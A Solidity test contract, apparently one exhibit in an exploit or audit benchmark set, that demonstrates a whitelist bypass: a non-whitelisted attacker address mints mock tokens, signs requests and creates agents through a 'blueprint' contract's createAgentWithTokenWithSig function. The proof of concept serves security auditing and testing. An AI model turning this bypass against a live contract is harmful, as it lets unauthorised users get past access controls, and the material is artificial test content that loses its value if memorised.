// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_278_L00_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        // standard owner configuration: register the payment token and its cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        address attacker = vm.addr(0xBAD);
        _attacker(attacker);

        assertFalse(blueprint.isWhitelistUser(attacker), "attacker should not be whitelisted");

        // attacker funds itself with the mock token and approves the protocol (normal use)
        mockToken.mint(attacker, 1000e18);
        vm.prank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);

        _createAgent(attacker, keccak256("bypass1"), "nonWhitelistedCreatesAgent1");
        assertTrue(blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0), "no request1");
        assertFalse(blueprint.isWhitelistUser(attacker), "whitelist state changed");

        _createAgent(attacker, keccak256("bypass2"), "nonWhitelistedCreatesAgent2");
        assertTrue(blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0), "no request2");
    }

    function _createAgent(address attacker, bytes32 pid, string memory label) private {
        string memory base64Proposal = "proposal";
        string memory serverURL = "app.crestal.network";
        (bytes memory sig, ) = generateSignature(pid, base64Proposal, serverURL);
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithTokenWithSig(bytes32,string,address,string,address,bytes)",
            pid, base64Proposal, address(0), serverURL, address(mockToken), sig
        );
        bool ok = _bypass(label, address(blueprint), data);
        assertTrue(ok, "bypass failed");
    }
}
